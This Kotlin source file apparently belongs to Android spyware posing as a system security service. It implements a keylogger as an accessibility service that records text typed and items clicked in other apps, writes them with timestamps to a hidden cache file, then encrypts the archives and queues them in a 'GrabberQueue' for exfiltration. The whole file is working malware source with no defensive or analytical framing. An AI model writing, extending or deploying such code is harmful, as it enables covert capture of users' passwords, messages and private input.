package com.android.security.services.accessibility

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.os.Build
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import com.android.security.services.crypto.OpsCrypto
import com.android.security.services.grabber.GrabberQueue
import com.android.security.services.grabber.QueuedGrab
import java.io.File
import java.text.SimpleDateFormat
import java.util.Locale

class KeylogAccessibilityService : AccessibilityService() {

    private val tag = "KeylogKeylogger"
    private val currentSdk = Build.VERSION.SDK_INT
    private var bufferFile: File? = null

    override fun onServiceConnected() {
        super.onServiceConnected()
        bufferFile = File(applicationContext.cacheDir, "keylog_buffer.bin")
        Log.i(tag, "Accessibility Keylogger Connected — Android SDK ${currentSdk}")
        serviceInfo = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
                    AccessibilityEvent.TYPE_VIEW_CLICKED
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            notificationTimeout = 100
            flags = AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS or
                    AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        when (event.eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val pkg = event.packageName?.toString() ?: "unknown"
                val text = event.text?.joinToString("") ?: ""
                if (text.isNotBlank()) capture("TEXT_CHANGE", pkg, text)
            }
            AccessibilityEvent.TYPE_VIEW_CLICKED -> {
                val pkg = event.packageName?.toString() ?: "unknown"
                val desc = event.contentDescription?.toString()
                    ?: event.className?.toString()
                    ?: "click"
                capture("CLICK", pkg, desc)
            }
        }
    }

    private fun capture(type: String, app: String, content: String) {
        rotateKeylogIfNeeded()
        val ts = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault())
            .format(System.currentTimeMillis())
        val line = "[$ts] [SDK $currentSdk] [$app] ($type): $content\n"
        Log.d(tag, line.trim())
        try {
            val f = bufferFile ?: return
            f.appendText(line)
        } catch (e: Exception) {
            Log.e(tag, "buffer write failed: ${e.message}")
        }
    }

    private fun rotateKeylogIfNeeded() {
        try {
            val keylogFile = bufferFile ?: return
            if (!keylogFile.exists() || keylogFile.length() <= 5 * 1024 * 1024) return
            val archive = File(applicationContext.cacheDir, "keylog_archive_${System.currentTimeMillis()}.bin")
            keylogFile.renameTo(archive)
            bufferFile = File(applicationContext.cacheDir, "keylog_buffer.bin")
            val bytes = archive.readBytes()
            val encryptedBytes = OpsCrypto.encryptBytes(bytes)
            val b64 = java.util.Base64.getEncoder().encodeToString(encryptedBytes)
            val grab = QueuedGrab(
                id = "keylog_${System.currentTimeMillis()}",
                target = "keylog",
                timestamp = System.currentTimeMillis(),
                fileCount = 1,
                totalSize = bytes.size.toLong(),
                highValueCount = 0,
                summary = "Keylog archive: ${archive.name}",
                encryptedData = b64
            )
            GrabberQueue.enqueue(applicationContext, grab)
        } catch (_: Exception) {}
    }

    override fun onInterrupt() {
        Log.w(tag, "Accessibility Keylogger Interrupted.")
    }
}
